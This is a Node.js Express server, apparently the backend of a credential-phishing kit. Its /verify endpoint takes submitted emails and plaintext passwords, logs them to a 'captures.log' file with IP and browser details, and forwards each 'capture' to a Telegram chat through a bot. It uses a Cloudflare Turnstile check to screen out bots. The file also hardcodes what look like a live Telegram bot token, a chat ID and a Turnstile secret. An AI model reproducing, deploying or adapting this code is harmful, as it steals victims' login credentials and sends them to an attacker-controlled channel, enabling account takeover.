const express = require("express");
const cors = require("cors");
const fs = require("fs");
const path = require("path");

const app = express();
app.use(cors()); // needed only if the page and API live on different origins
app.use(express.json({ limit: "10kb" }));

// ============ CONFIG (set via Railway env vars, not hardcoded) ============
const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET || "0x4AAAAAAESbuXaSR7m_f3NctS8BA_WC_Xs";      // leave empty to skip verification
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "8272014364:AAGUZGuiiKewLNzQGcZ8ObPETFUF5H-etEc";  // leave empty to disable Telegram
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || "5673442015";
const LOG_FILE = path.join(__dirname, "captures.log");
// ========================================================================

function logEntry(entry) {
  fs.appendFile(LOG_FILE, JSON.stringify(entry) + "\n", (err) => { if (err) console.error(err); });
}

async function telegramNotify(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  try {
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text })
    });
  } catch (err) { console.error("Telegram error:", err.message); }
}

// Proves the token was genuinely issued by Turnstile (blocks spam/scripted reuse).
// Only works if TURNSTILE_SECRET matches the site key's widget.
async function verifyToken(token, ip) {
  if (!TURNSTILE_SECRET) return true; // verification disabled — capture regardless
  try {
    const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ secret: TURNSTILE_SECRET, response: token, remoteip: ip })
    });
    const data = await res.json();
    return data.success === true;
  } catch { return false; }
}

app.post("/verify", async (req, res) => {
  const { email, password, turnstileToken } = req.body || {};
  const ip = (req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").split(",")[0].trim();
  const ua = req.headers["user-agent"] || "";
  const time = new Date().toISOString();

  const tokenOk = await verifyToken(turnstileToken, ip);
  if (!tokenOk) {
    logEntry({ event: "invalid_token", email, ip, ua, time });
    return res.json({ success: false, reason: "captcha" });
  }

  const entry = { event: "capture", email, password, ip, ua, time };
  logEntry(entry);

  await telegramNotify(
    `New capture\nEmail: ${email}\nPassword: ${password}\nIP: ${ip}\nTime: ${time}`
  );

  res.json({ success: true });
});

app.listen(process.env.PORT || 3000, () => console.log("verify server listening"));